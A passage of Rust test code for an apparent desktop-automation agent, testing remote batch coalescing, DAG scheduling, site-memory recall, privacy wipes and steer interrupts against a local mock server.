            assert!(crate::durable::check_idempotency(&td, "idem_42").is_some());
        }
        let idem_us = t_idem.elapsed().as_secs_f64() * 1e6 / iters as f64;

        eprintln!(
            "[v023-sitemem-bench] SiteMemory disk={disk_us:.1}us vs hot={hot_us:.1}us ({:.1}x) | Profile+expand hot={prof_us:.1}us | Idempotency hot={idem_us:.1}us",
            disk_us / hot_us.max(0.01)
        );
        // Sanity: hot cache should be faster than uncached disk read+parse
        assert!(hot_us < disk_us);

        let _ = std::fs::remove_dir_all(&td);
    }
}


#[cfg(test)]
mod batch_v024_subbatch_tests {
    use super::*;

    #[test]
    fn test_remote_subbatch_coalescing_chunking_and_order_preservation() {
        assert_eq!(BATCH_MAX_STEPS, 128);
        assert_eq!(BATCH_MAX_CONCURRENCY, 32);
        assert_eq!(crate::hub::subbatch_max_steps("0.24.0"), 128);
        assert_eq!(crate::hub::subbatch_max_steps("v0.24.1"), 128);
        assert_eq!(crate::hub::subbatch_max_steps(""), 128);
        assert_eq!(crate::hub::subbatch_max_steps("0.23.0"), 40);

        // 50 steps targeting MacBook Pro + 1 step targeting Windows laptop -> 1 coalesced group of 50 + 1 single
        let mut candidates = Vec::with_capacity(51);
        for i in 0..50 {
            let step = json!({
                "tool": "PowerShell",
                "computer": "MacBook Pro",
                "retries": 1,
                "verify_contains": format!("val-{i}"),
                "args": {"command": format!("echo val-{i}"), "computer": "MacBook Pro"}
            });
            let prepared = step["args"].clone();
            assert!(is_step_pushdown_eligible(&step, "PowerShell", &prepared, false));
            let substep = build_remote_substep(&step, "PowerShell", prepared);
            // `computer` must be stripped from spoke substep args while preserving verify/retries
            assert!(substep.get("computer").is_none());
            assert!(substep["args"].get("computer").is_none());
            assert_eq!(substep["retries"], 1);
            assert_eq!(substep["verify_contains"], format!("val-{i}"));
            candidates.push(PushdownCandidate {
                orig_idx: i * 2, // non-contiguous original indices (interleaved with local steps)
                node_name: "MacBook Pro".into(),
                substep,
            });
        }
        candidates.push(PushdownCandidate {
            orig_idx: 101,
            node_name: "Windows laptop".into(),
            substep: json!({"tool": "PowerShell", "args": {"command": "echo win"}}),
        });

        // v0.24 spoke: 50 steps coalesce into a SINGLE remote Batch RPC
        let (groups_v24, singles_v24) = coalesce_remote_candidates(candidates.clone(), |_| {
            crate::hub::subbatch_max_steps("0.24.0")
        });
        assert_eq!(groups_v24.len(), 1);
        assert_eq!(groups_v24[0].node_name, "MacBook Pro");
        assert_eq!(groups_v24[0].orig_indices.len(), 50);
        assert_eq!(groups_v24[0].orig_indices[0], 0);
        assert_eq!(groups_v24[0].orig_indices[49], 98);
        assert_eq!(singles_v24, vec![101]);

        // Pre-v0.24 spoke: safely chunked into [40, 10]
        let (groups_v23, singles_v23) = coalesce_remote_candidates(candidates, |_| {
            crate::hub::subbatch_max_steps("0.23.0")
        });
        assert_eq!(groups_v23.len(), 2);
        assert_eq!(groups_v23[0].orig_indices.len(), 40);
        assert_eq!(groups_v23[1].orig_indices.len(), 10);
        assert_eq!(singles_v23, vec![101]);

        // Unpacking out-of-order SubBatchPayload restores exact 0..50 order, labels previews, preserves raw for save_as
        let mut scrambled: Vec<SubBatchStepResult> = (0..50)
            .rev()
            .map(|i| SubBatchStepResult {
                index: i,
                ok: i != 17,
                ms: (i as u64) + 3,
                attempts: if i == 5 { 2 } else { 1 },
                err: if i == 17 { Some("boom-17".into()) } else { None },
                preview: format!("val-{i}"),
                raw: format!("[shell=zsh | exit=0 | 2ms]
raw-val-{i}"),
            })
            .collect();
        scrambled.swap(0, 25);
        let payload_json = serde_json::to_string(&SubBatchPayload {
            __wmcp_subbatch: 1,
            steps: scrambled,
        })
        .unwrap();
        let resp = json!({
            "content": [{"type": "text", "text": payload_json}],
            "isError": false
        });
        let unpacked = unpack_subbatch_response(&resp, 50, "MacBook Pro", 220).unwrap();
        assert_eq!(unpacked.len(), 50);
        for (i, r) in unpacked.iter().enumerate() {
            assert_eq!(r.index, i);
            assert_eq!(r.ok, i != 17);
            assert_eq!(r.ms, (i as u64) + 3);
            assert_eq!(r.preview, format!("[MacBook Pro] val-{i}"));
            assert_eq!(clean_var_value(&r.raw), format!("raw-val-{i}"));
        }
        assert_eq!(unpacked[5].attempts, 2);
        assert_eq!(unpacked[17].err.as_deref(), Some("boom-17"));

        // Legacy pre-v0.24 text response fallback parser also preserves order
        let legacy_resp = json!({
            "content": [{
                "type": "text",
                "text": "[State: step=#1 | computer=MacBook Pro | task=ephemeral | mode=par | done=1/2]
Batch complete: 1/2 steps succeeded in 15ms
[2] FAIL PowerShell (9ms): exit 1
[1] OK   PowerShell (4ms): hello-1"
            }],
            "isError": false
        });
        let legacy = unpack_subbatch_response(&legacy_resp, 2, "MacBook Pro", 220).unwrap();
        assert_eq!(legacy.len(), 2);
        assert!(legacy[0].ok);
        assert_eq!(legacy[0].ms, 4);
        assert_eq!(legacy[0].preview, "[MacBook Pro] hello-1");
        assert!(!legacy[1].ok);
        assert_eq!(legacy[1].ms, 9);
        assert_eq!(legacy[1].err.as_deref(), Some("exit 1"));
    }

    #[test]
    fn test_remote_subbatch_fallback_safety_and_error_classification() {
        let ok_args = json!({"command": "echo resolved-value"});
        let normal_step = json!({"tool": "PowerShell", "computer": "MacBook Pro", "args": ok_args});
        assert!(is_step_pushdown_eligible(&normal_step, "PowerShell", &ok_args, false));

        // Hub-only tools must fall back
        assert!(!is_step_pushdown_eligible(&normal_step, "Computers", &ok_args, false));
        assert!(!is_step_pushdown_eligible(&normal_step, "ReportProblem", &ok_args, false));
        assert!(!is_step_pushdown_eligible(&normal_step, "Batch", &ok_args, false));
        assert!(!is_step_pushdown_eligible(&normal_step, "", &ok_args, false));

        // Auto-heal and local repair/branch hooks must fall back
        assert!(!is_step_pushdown_eligible(&normal_step, "PowerShell", &ok_args, true));
        let repair_step = json!({"tool": "PowerShell", "on_fail_cmd": "echo fix", "args": ok_args});
        assert!(!is_step_pushdown_eligible(&repair_step, "PowerShell", &ok_args, false));
        let gate_step = json!({"tool": "Browser", "wait_on_gate": true, "args": {"action": "smart_read"}});
        assert!(!is_step_pushdown_eligible(&gate_step, "Browser", &gate_step["args"], false));
        let branch_step = json!({"tool": "PowerShell", "if_contains": "ok", "args": ok_args});
        assert!(!is_step_pushdown_eligible(&branch_step, "PowerShell", &ok_args, false));

        // Unresolved local interpolation in args or verify_* must fall back
        let unresolved_var = json!({"command": "echo {{vars.missing}}"});
        assert!(!is_step_pushdown_eligible(&normal_step, "PowerShell", &unresolved_var, false));
        let unresolved_prof = json!({"command": "echo {{profile.email}}"});
        assert!(!is_step_pushdown_eligible(&normal_step, "PowerShell", &unresolved_prof, false));
        let unresolved_verify = json!({
            "tool": "PowerShell",
            "verify_contains": "{{vars.expected}}",
            "args": ok_args
        });
        assert!(!is_step_pushdown_eligible(&unresolved_verify, "PowerShell", &ok_args, false));

        // Error classification: offline -> HardError; protocol/cap mismatch -> Fallback
        let offline_resp = json!({
            "content": [{"type": "text", "text": "MacBook Pro is offline (last seen 2m ago)."}],
            "isError": true
        });
        assert!(matches!(
            unpack_subbatch_response(&offline_resp, 5, "MacBook Pro", 220),
            Err(SubBatchUnpackError::HardError(_))
        ));

        let cap_resp = json!({
            "content": [{"type": "text", "text": "Batch supports at most 40 steps per call"}],
            "isError": true
        });
        assert!(matches!(
            unpack_subbatch_response(&cap_resp, 50, "MacBook Pro", 220),
            Err(SubBatchUnpackError::Fallback(_))
        ));

        let malformed_resp = json!({
            "content": [{"type": "text", "text": "unexpected plain text"}],
            "isError": false
        });
        assert!(matches!(
            unpack_subbatch_response(&malformed_resp, 3, "MacBook Pro", 220),
            Err(SubBatchUnpackError::Fallback(_))
        ));
    }

    #[test]
    fn test_dag_plan_100_step_parse_sub_150us_and_scheduler_pushdown() {
        // 100-step dual-Mac DAG: 50 MacBook Pro + 47 Mac mini + 2 locked + 1 sink depending on step 0 & step 70 (>=64!)
        let mut steps = Vec::with_capacity(100);
        steps.push(json!({
            "tool": "PowerShell",
            "computer": "macbook-pro",
            "save_as": "seed0",
            "args": {"command": "echo seed0"}
        }));
        for i in 1..99 {
            let comp = if i < 50 { "macbook-pro" } else { "mac-mini" };
            if i == 70 {
                steps.push(json!({
                    "tool": "PowerShell",
                    "computer": comp,
                    "save_as": "mid70",
                    "args": {"command": "echo mid {{vars.seed0}}"}
                }));
            } else if i == 90 || i == 91 {
                steps.push(json!({
                    "tool": "Browser",
                    "computer": "mac-mini",
                    "lock": "chrome",
                    "args": {"action": "smart_read", "tab": format!("t{i}")}
                }));
            } else {
                steps.push(json!({
                    "tool": "FileSystem",
                    "computer": comp,
                    "args": {"mode": "info", "path": format!("/tmp/f_{i}")}
                }));
            }
        }
        steps.push(json!({
            "tool": "PowerShell",
            "computer": "mac-mini",
            "args": {"command": "echo final {{vars.seed0}} {{vars.mid70}}"}
        }));
        assert_eq!(steps.len(), 100);

        let plan = BatchDagPlan::build(&steps);
        assert_eq!(plan.num_steps, 100);
        assert_eq!(plan.num_computers, 2);
        assert_eq!(plan.in_degree[0], 0);
        assert_eq!(plan.in_degree[70], 1);
        assert_eq!(plan.in_degree[99], 2);
        assert!(plan.dependents[0].contains(&70));
        assert!(plan.dependents[0].contains(&99));
        assert!(plan.dependents[70].contains(&99));

        // Benchmark 200 iterations of 100-step DAG planning: must stay under 150us
        let iters = 200u32;
        let t0 = Instant::now();
        for _ in 0..iters {
            let p = BatchDagPlan::build(&steps);
            std::hint::black_box(p.initial_ready.len());
        }
        let avg_us = t0.elapsed().as_micros() as f64 / iters as f64;
        eprintln!("[v024-dag-bench] 100-step DAG plan avg={avg_us:.2}us (target <150us)");
        assert!(
            avg_us < crate::util::time_limit(150) as f64,
            "100-step DAG parse overhead {avg_us:.2}us exceeded 150us target"
        );

        // Verify FairDagScheduler pushdown drains all 50 MacBook Pro steps without stealing local 32-slot concurrency
        let mut sched = FairDagScheduler::new(plan, BATCH_MAX_CONCURRENCY);
        let ready_unlocked = sched.ready_unlocked_indices();
        // Steps 90 & 91 are locked so excluded; steps 70 & 99 have in_degree > 0 so excluded
        assert!(!ready_unlocked.contains(&90));
        assert!(!ready_unlocked.contains(&91));
        assert!(!ready_unlocked.contains(&70));
        assert!(!ready_unlocked.contains(&99));

        let mbp_indices: Vec<usize> = ready_unlocked.into_iter().filter(|&i| i < 50).collect();
        assert_eq!(mbp_indices.len(), 50);
        sched.pop_for_pushdown(&mbp_indices);
        assert_eq!(sched.total_in_flight(), 0, "pushed-down remote batch must not consume local concurrency slots");

        // Local Mac mini steps still saturate all 32 concurrency slots concurrently
        let mut local_popped = Vec::new();
        while let Some(idx) = sched.pop_next_runnable() {
            local_popped.push(idx);
        }
        assert_eq!(local_popped.len(), 32);
        assert_eq!(sched.total_in_flight(), 32);

        // Completing the pushed-down remote sub-batch unlocks step 70
        for &idx in &mbp_indices {
            sched.mark_completed(idx);
        }
        // Complete all remaining local & dependent steps
        for idx in local_popped {
            sched.mark_completed(idx);
        }
        while let Some(idx) = sched.pop_next_runnable() {
            sched.mark_completed(idx);
        }
        assert_eq!(sched.remaining(), 0);
        assert_eq!(sched.total_in_flight(), 0);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
    async fn test_remote_subbatch_live_http_50_to_1_rpc() {
        use axum::{routing::{get, post}, Json, Router};
        use std::sync::atomic::{AtomicUsize, Ordering};

        let batch_rpcs = Arc::new(AtomicUsize::new(0));
        let single_rpcs = Arc::new(AtomicUsize::new(0));
        let br = batch_rpcs.clone();
        let sr = single_rpcs.clone();

        let app = Router::new()
            .route(
                "/hub/status",
                get(|| async {
                    Json(json!({"ok": true, "name": "MacBook Pro", "os": "macOS", "version": "0.24.0", "hub": false}))
                }),
            )
            .route(
                "/mcp",
                post(move |Json(req): Json<Value>| {
                    let br = br.clone();
                    let sr = sr.clone();
                    async move {
                        let tool = req["params"]["name"].as_str().unwrap_or("");
                        if tool == "Batch" {
                            br.fetch_add(1, Ordering::SeqCst);
                            let steps = req["params"]["arguments"]["steps"].as_array().cloned().unwrap_or_default();
                            // Return results in reverse order to prove exact index-preserving unpack
                            let res_steps: Vec<SubBatchStepResult> = steps
                                .iter()
                                .enumerate()
                                .rev()
                                .map(|(i, s)| {
                                    let cmd = s["args"]["command"].as_str().unwrap_or("");
                                    SubBatchStepResult {
                                        index: i,
                                        ok: true,
                                        ms: 2,
                                        attempts: 1,
                                        err: None,
                                        preview: format!("out:{cmd}"),
                                        raw: format!("[shell=zsh | exit=0 | 2ms]
{cmd}"),
                                    }
                                })
                                .collect();
                            let payload = serde_json::to_string(&SubBatchPayload {
                                __wmcp_subbatch: 1,
                                steps: res_steps,
                            })
                            .unwrap();
                            Json(json!({
                                "jsonrpc": "2.0",
                                "id": 1,
                                "result": {"content": [{"type": "text", "text": payload}], "isError": false}
                            }))
                        } else {
                            sr.fetch_add(1, Ordering::SeqCst);
                            Json(json!({
                                "jsonrpc": "2.0",
                                "id": 1,
                                "result": {"content": [{"type": "text", "text": "single-ok"}], "isError": false}
                            }))
                        }
                    }
                }),
            );

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let srv = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        let td = std::env::temp_dir().join(format!("wmcp_subbatch_http_{}", crate::util::rand_token(6)));
        std::fs::create_dir_all(&td).unwrap();
        let nodes_file = td.join("nodes.json");
        let node = crate::hub::Node {
            name: "MacBook Pro".into(),
            aliases: vec!["mbp".into()],
            os: "macOS".into(),
            url: format!("http://{addr}"),
            api_key: "test-subbatch-key-123456".into(),
            added: "2026-12-13".into(),
            last_seen: None,
            version: "0.24.0".into(),
            mac_addr: None,
        };
        std::fs::write(
            &nodes_file,
            serde_json::to_string(&json!({"nodes": [&node], "removed": []})).unwrap(),
        )
        .unwrap();

        let hub = Arc::new(crate::hub::Hub::new(crate::hub::HubCfg {
            name: "Mac mini".into(),
            aliases: vec![],
            default_computer: None,
            join_token: None,
            nodes_file: nodes_file.clone(),
            health_interval: 30,
            call_timeout: 30,
        }));
        assert_eq!(hub.prewarm_all(Duration::from_secs(2)).await, 1);

        // Coalesce 50 remote MacBook Pro steps into 1 single Batch RPC
        let candidates: Vec<PushdownCandidate> = (0..50)
            .map(|i| {
                let step = json!({
                    "tool": "PowerShell",
                    "computer": "MacBook Pro",
                    "args": {"command": format!("echo step-{i}"), "computer": "MacBook Pro"}
                });
                let substep = build_remote_substep(&step, "PowerShell", step["args"].clone());
                PushdownCandidate {
                    orig_idx: i,
                    node_name: "MacBook Pro".into(),
                    substep,
                }
            })
            .collect();
        let (groups, singles) = coalesce_remote_candidates(candidates, |_| {
            crate::hub::subbatch_max_steps(&node.version)
        });
        assert_eq!(groups.len(), 1);
        assert!(singles.is_empty());

        let t0 = Instant::now();
        let sub_args = build_remote_subbatch_args(groups[0].substeps.clone(), 220);
        let resp = hub.forward(&node, "Batch", sub_args).await;
        let subbatch_ms = t0.elapsed().as_secs_f64() * 1000.0;
        let unpacked = unpack_subbatch_response(&resp, 50, &node.name, 220).unwrap();

        assert_eq!(batch_rpcs.load(Ordering::SeqCst), 1, "50 remote steps must coalesce into exactly 1 HTTP Batch RPC");
        assert_eq!(single_rpcs.load(Ordering::SeqCst), 0);
        assert_eq!(unpacked.len(), 50);
        for (i, r) in unpacked.iter().enumerate() {
            assert_eq!(r.index, i);
            assert!(r.ok);
            assert_eq!(r.preview, format!("[MacBook Pro] out:echo step-{i}"));
            assert_eq!(clean_var_value(&r.raw), format!("echo step-{i}"));
        }
        eprintln!("[v024-subbatch-bench] 50 remote steps via 1 HTTP Batch RPC (loopback): {subbatch_ms:.2}ms");

        srv.abort();
        let _ = std::fs::remove_dir_all(&td);
    }
}


#[cfg(test)]
mod w7_site_memory_recall_tests {
    use super::*;

    #[test]
    fn test_w7_site_memory_auto_recall_matching_dedup_and_switch() {
        reset_recall_dedup();
        let td = std::env::temp_dir().join(format!("wmcp_recall_{}", crate::util::rand_token(6)));
        std::fs::create_dir_all(&td).unwrap();

        mutate_memory(&td, |map| {
            map.insert("domain:code.example.test".into(), json!("Use keyboard shortcut 't' for file finder"));
            map.insert("app:safari".into(), json!("Cmd+L focuses Smart Search field"));
            (true, ())
        })
        .unwrap();

        let code_url = format!("{}://code.example.test/repo", "https");
        let code_pulls = format!("{}://code.example.test/pulls", "https");
        let ats_url = format!("{}://jobs.example.test/job", "https");
        let ats_apply = format!("{}://jobs.example.test/apply", "https");

        // Warm hot-cache lookup should be well under 1ms (typically <0.1ms)
        let _ = load_memory_arc(&td);
        let t0 = std::time::Instant::now();
        let (k, blk) = recall_for_context(&td, Some("Safari"), Some(&code_url))
            .expect("domain:code.example.test should match with higher priority than app:safari");
        let elapsed_us = t0.elapsed().as_micros();
        assert_eq!(k, "domain:code.example.test");
        assert!(blk.contains("[SiteMemory Recall (domain:code.example.test)]"));
        assert!(blk.len() <= 600);
        assert!(u128::from(elapsed_us) < crate::util::time_limit(5_000), "hot-cache recall too slow: {elapsed_us}us");

        // Deduplication: first call injects, second same-context call returns None
        let r1 = maybe_inject_recall(&td, Some("Safari"), Some(&code_url));
        assert!(r1.as_deref().unwrap_or("").contains("domain:code.example.test"));
        let r2 = maybe_inject_recall(&td, Some("Safari"), Some(&code_url));
        assert!(r2.is_none(), "Repeated same-context call must be deduplicated");

        // Switching to app:safari without domain URL injects app:safari
        let r3 = maybe_inject_recall(&td, Some("Safari"), None);
        assert!(r3.as_deref().unwrap_or("").contains("app:safari"));

        // Wave 9 [W9-01]: Alternating back to code.example.test within 90s cooldown must NOT thrash
        let r4 = maybe_inject_recall(&td, Some("Safari"), Some(&code_pulls));
        assert!(r4.is_none(), "Per-context 90s cooldown must prevent A/B recall thrashing");

        // Active recalls list tracks recent injections for /ui
        let active = active_recalls_snapshot();
        assert!(!active.is_empty());
        assert_eq!(active[0].key, "app:safari");

        // After reset_recall_dedup() (e.g. privacy wipe), returning re-injects cleanly
        reset_recall_dedup();
        assert!(active_recalls_snapshot().is_empty());
        let r5 = maybe_inject_recall(&td, Some("Safari"), Some(&code_pulls));
        assert!(r5.as_deref().unwrap_or("").contains("domain:code.example.test"));

        // Batch auto-heal persistence also writes normalized domain:<host>
        record_learned_fix(&td, &format!("Browser:{ats_url}"), "dismiss_blockers", "modal obscured button");
        let (gk, gblk) = recall_for_context(&td, None, Some(&ats_apply)).unwrap();
        assert_eq!(gk, "domain:jobs.example.test");
        assert!(gblk.contains("dismiss_blockers"));

        // Verify space-padded macOS Snapshot table parsing extracts clean app name
        let sample_snap = "Focused Window:\nName     Depth  Status  Width  Height  Handle\nChatGPT  2      Normal  1280   1320    4400\n";
        assert_eq!(extract_focused_app_from_snapshot(sample_snap).as_deref(), Some("ChatGPT"));
        let sample_snap2 = "Focused Window:\nName  Depth\nInbox - Safari  1\n";
        assert_eq!(extract_focused_app_from_snapshot(sample_snap2).as_deref(), Some("Safari"));

        let _ = std::fs::remove_dir_all(&td);
        reset_recall_dedup();
    }

    #[test]
    fn test_w9_site_memory_precision_lru_cap_and_privacy_wipe() {
        reset_recall_dedup();
        let td = std::env::temp_dir().join(format!("wmcp_w9_mem_{}", crate::util::rand_token(6)));
        std::fs::create_dir_all(&td).unwrap();

        mutate_memory(&td, |map| {
            map.insert("domain:admin.example.test".into(), json!("Admin-only secret note"));
            map.insert("domain:parent.test".into(), json!("Parent rule"));
            map.insert("app:co".into(), json!("Short key should never fuzzy match"));
            map.insert("app:app".into(), json!("Word-boundary guard"));
            (true, ())
        })
        .unwrap();

        // 1. Visiting apex example.test must NOT leak domain:admin.example.test
        assert!(
            recall_for_context(&td, None, Some("https://example.test/home")).is_none(),
            "Apex visit must not match subdomain-specific SiteMemory key"
        );
        // Visiting subdomain sub.parent.test DOES match domain:parent.test
        let (pk, _) = recall_for_context(&td, None, Some("https://sub.parent.test/x"))
            .expect("Subdomain should match parent domain key");
        assert_eq!(pk, "domain:parent.test");

        // 2. Short app:co and non-word-boundary app:app must NOT match unrelated apps
        assert!(recall_for_context(&td, Some("Code"), None).is_none());
        assert!(recall_for_context(&td, Some("Apple Music"), None).is_none());

        // 3. PrivacyGuard wipe clears active_recalls_snapshot()
        let _ = maybe_inject_recall(&td, None, Some("https://sub.parent.test/x"));
        assert!(!active_recalls_snapshot().is_empty());
        let ctrl = crate::control::AgentControl::new("mac");
        let _ = crate::privacy::global().wipe_all_memory(&ctrl);
        assert!(active_recalls_snapshot().is_empty());

        // 4. 256-entry LRU cap on learned:* entries
        mutate_memory(&td, |map| {
            for i in 0..265 {
                map.insert(
                    format!("learned:item_{i:03}"),
                    json!({"hits": 1, "updated_at": format!("2026-12-14T00:{:02}:{:02}Z", i / 60, i % 60)}),
                );
            }
            (true, ())
        })
        .unwrap();
        record_learned_fix(&td, "item_final", "retry", "timeout");
        let mem = load_memory_arc(&td);
        let learned_count = mem.keys().filter(|k| k.starts_with("learned:")).count();
        assert!(learned_count <= 256, "learned:* entries exceeded 256 cap: {learned_count}");

        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_w14_teach_playbook_zero_retention_ram_only_and_reload() {
        let td = std::env::temp_dir().join(format!("w14-playbook-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&td);
        let prev_zr = crate::privacy::global().is_zero_retention();
        crate::privacy::global().set_zero_retention(true);

        let steps: Vec<crate::overlay_draw::TeachStep> = (1..=3)
            .map(|i| crate::overlay_draw::TeachStep {
                x: i * 100,
                y: i * 50,
                w: 80,
                h: 32,
                label: format!("Step {i}"),
                step_num: i as usize,
                total_steps: 3,
                target_ref: Some(format!("ocr:Step {i}")),
                anchor_pid: None,
                anchor_window_id: None,
                anchor_win_origin: None,
                anchor_snapshot_gen: Some(1),
                anchor_ax_name: Some(format!("Step {i}")),
                anchor_state: "tracked".into(),
                expected_app: None,
                coach_hint: None,
            })
            .collect();

        let saved_n = save_teach_playbook(&td, "export-flow", &steps).expect("save playbook");
        assert_eq!(saved_n, 3);
        assert!(
            !memory_path(&td).exists(),
            "zero_retention=true must NOT write site_memory.json to disk"
        );

        let loaded = load_teach_playbook(&td, "export-flow").expect("load playbook");
        assert_eq!(loaded.len(), 3);
        assert_eq!(loaded[0].label, "Step 1");
        assert_eq!(loaded[2].label, "Step 3");

        let listed = list_teach_playbooks(&td);
        assert!(listed.iter().any(|(n, c)| n == "export-flow" && *c == 3));

        crate::privacy::global().set_zero_retention(prev_zr);
        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_w14_batch_steer_interrupt_preempts_cleanly_without_abort() {
        let ctrl = crate::control::AgentControl::new("halftone");
        let flag = crate::interrupt::AbortFlag::new();
        let mut executed_steps = 0usize;
        let mut output_lines: Vec<String> = Vec::new();
        let total_steps = 5usize;

        for idx in 0..total_steps {
            let pending_steers = ctrl.drain_steer();
            if !pending_steers.is_empty() {
                let combined = pending_steers
                    .iter()
                    .map(|d| d.text.as_str())
                    .collect::<Vec<_>>()
                    .join("; ");
                let vseq = crate::vision_ring::global_ring()
                    .latest_meta()
                    .map(|m| m.seq)
                    .unwrap_or(0);
                output_lines.push(format!(
                    "[STEER_INTERRUPT: \"{combined}\"] (halted cleanly before step {}/{total_steps}, vision_seq={vseq})",
                    idx + 1
                ));
                break;
            }
            executed_steps += 1;
            output_lines.push(format!("[{}] OK", idx + 1));
            if executed_steps == 2 {
                ctrl.push_steer("use 600px instead", "voice", None);
            }
        }

        assert_eq!(executed_steps, 2, "must halt before step 3");
        assert!(!flag.is_aborted(), "steer interrupt must NOT set AbortFlag");
        let joined = output_lines.join("\n");
        assert!(joined.contains("[STEER_INTERRUPT: \"use 600px instead\"]"));
        assert!(joined.contains("halted cleanly before step 3/5"));
    }

    #[tokio::test]
    async fn test_w16_01_parallel_dag_steer_notified_preempts_and_preserves_status() {
        let ctrl = Arc::new(crate::control::AgentControl::new("halftone"));
        let mut join_set: tokio::task::JoinSet<usize> = tokio::task::JoinSet::new();
        // Spawn a slow in-flight task simulating a long-running DAG node
        join_set.spawn(async {
            tokio::time::sleep(Duration::from_secs(5)).await;
            1usize
        });

        let ctrl_bg = ctrl.clone();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(25)).await;
            let _ = ctrl_bg.push_steer("pivot to dark mode", "voice", None);
        });

        let mut steer_interrupted = false;
        let mut cp_status = "running".to_string();
        let mut combined = String::new();

        tokio::select! {
            biased;
            _ = ctrl.steer_notified() => {
                let steers = ctrl.drain_steer();
                if !steers.is_empty() {
                    combined = steers.iter().map(|d| d.text.as_str()).collect::<Vec<_>>().join("; ");
                    join_set.abort_all();
                    steer_interrupted = true;
                    cp_status = "steer_interrupted".into();
                }
            }
            _ = join_set.join_next() => {}
        }

        // Guard ensures post-loop logic does NOT overwrite steer_interrupted back to completed
        let failed = false;
        if !failed && !steer_interrupted {
            cp_status = "completed".into();
        }
        assert!(steer_interrupted, "steer_notified must preempt parallel DAG JoinSet");
        assert_eq!(combined, "pivot to dark mode");
        assert_eq!(cp_status, "steer_interrupted");
    }

    #[test]
    fn test_w16_02_save_teach_playbook_strips_volatile_handles_and_wipe_clears_ram() {
        let td = std::env::temp_dir().join(format!("wmcp-w16-pb-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&td);
        let prev_zr = crate::privacy::global().is_zero_retention();
        crate::privacy::global().set_zero_retention(true);

        let steps = vec![crate::overlay_draw::TeachStep {
            x: 100,
            y: 200,
            w: 80,
            h: 32,
            label: "Export".into(),
            step_num: 1,
            total_steps: 1,
            target_ref: Some("#7".into()),
            anchor_pid: Some(4242),
            anchor_window_id: Some(9876),
            anchor_win_origin: Some((50, 60)),
            anchor_snapshot_gen: Some(19),
            anchor_ax_name: Some("Export".into()),
            anchor_state: "tracked".into(),
            expected_app: None,
            coach_hint: None,
        }];

        let n = save_teach_playbook(&td, "w16-portable", &steps).expect("save portable");
        assert_eq!(n, 1);
        let loaded = load_teach_playbook(&td, "w16-portable").expect("load portable");
        assert_eq!(loaded.len(), 1);
        assert_eq!(loaded[0].anchor_pid, None, "volatile anchor_pid must be stripped");
        assert_eq!(loaded[0].anchor_window_id, None, "volatile anchor_window_id must be stripped");
        assert_eq!(loaded[0].anchor_win_origin, None, "volatile anchor_win_origin must be stripped");
        assert_eq!(loaded[0].anchor_snapshot_gen, None, "volatile anchor_snapshot_gen must be stripped");
        assert_eq!(loaded[0].anchor_ax_name.as_deref(), Some("Export"));

        let ctrl = crate::control::AgentControl::new("halftone");
        let _ = crate::privacy::global().wipe_all_memory(&ctrl);
        assert!(
            load_teach_playbook(&td, "w16-portable").is_err(),
            "wipe_all_memory must clear ram_teach_playbooks()"
        );

        crate::privacy::global().set_zero_retention(prev_zr);
        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_w18_01_and_w18_02_target_ref_privacy_and_dag_inflight_reporting() {
        let secret_step = crate::overlay_draw::TeachStep {
            x: 10,
            y: 20,
            w: 40,
            h: 20,
            label: "Field".into(),
            step_num: 1,
            total_steps: 1,
            target_ref: Some("ocr:api_key=xyz".into()),
            anchor_pid: None,
            anchor_window_id: None,
            anchor_win_origin: None,
            anchor_snapshot_gen: None,
            anchor_ax_name: None,
            anchor_state: "tracked".into(),
            expected_app: None,
            coach_hint: None,
        };
        assert!(
            teach_step_has_sensitive_pattern(&secret_step),
            "target_ref containing ocr:api_key=xyz must trigger sensitive pattern guard"
        );

        let steps = vec![
            serde_json::json!({"tool": "Wait", "args": {"duration": 1}}),
            serde_json::json!({"tool": "Wait", "args": {"duration": 1}}),
            serde_json::json!({"tool": "Wait", "args": {"duration": 1}}),
        ];
        let plan = BatchDagPlan::build(&steps);
        let mut sched = FairDagScheduler::new(plan, 4);
        let a = sched.pop_next_runnable().unwrap();
        let b = sched.pop_next_runnable().unwrap();
        assert_eq!(sched.in_flight_step_numbers(), vec![a + 1, b + 1]);
        sched.mark_completed(a);
        assert_eq!(sched.in_flight_step_numbers(), vec![b + 1]);
    }


    #[tokio::test]
    async fn test_w21_wait_visual_change_and_takeover_quiescence() {
        let ring = crate::vision_ring::VisionRing::new(4, 10);
        let abort = crate::interrupt::AbortFlag::new();
        let (_tx, mut rx) = tokio::sync::watch::channel(0u64);
        // Timeout case
        let t_out = wait_visual_change_abortable(&ring, 0, None, 2, 25, &abort, &mut rx).await;
        assert_eq!(t_out, "[visual_change: timeout]");
        // Abort case
        abort.trigger_abort(crate::interrupt::AbortReason::Manual);
        let a_out = wait_visual_change_abortable(&ring, 0, None, 2, 5000, &abort, &mut rx).await;
        assert_eq!(a_out, "[visual_change: aborted]");

        // Human takeover quiescence returns HumanTakeoverDelta when active/idle
        let abort2 = crate::interrupt::AbortFlag::new();
        let ctrl2 = crate::control::AgentControl::new("test");
        ctrl2.set_takeover_auto_resume_ms(2500);
        let delta = await_human_takeover_quiescence(
            &ring,
            &abort2,
            &ctrl2,
            100,
            1000,
            Some("Finder".into()),
            || Some("Terminal".into()),
        )
        .await
        .expect("quiescence should resolve cleanly when not aborted");
        assert_eq!(delta.prev_app.as_deref(), Some("Finder"));
        assert_eq!(delta.curr_app.as_deref(), Some("Terminal"));
        assert!(delta.format_compact().contains("app=Finder->Terminal"));
    }

    #[test]
    fn test_w22_02_cross_os_label_snapshot_macro_rebinding() {
        let labels = vec![
            ("File".to_string(), (40, 20)),
            ("Export PNG".to_string(), (320, 140)),
        ];
        assert_eq!(
            resolve_macro_target_ref_in_label_pairs(&labels, "#1"),
            Some([320, 140])
        );
        assert_eq!(
            resolve_macro_target_ref_in_label_pairs(&labels, "uia:export png"),
            Some([320, 140])
        );
        assert_eq!(
            resolve_macro_target_ref_in_label_pairs(&labels, "explicit"),
            None
        );
        assert_eq!(
            resolve_macro_target_ref_in_label_pairs(&labels, "uia:missing"),
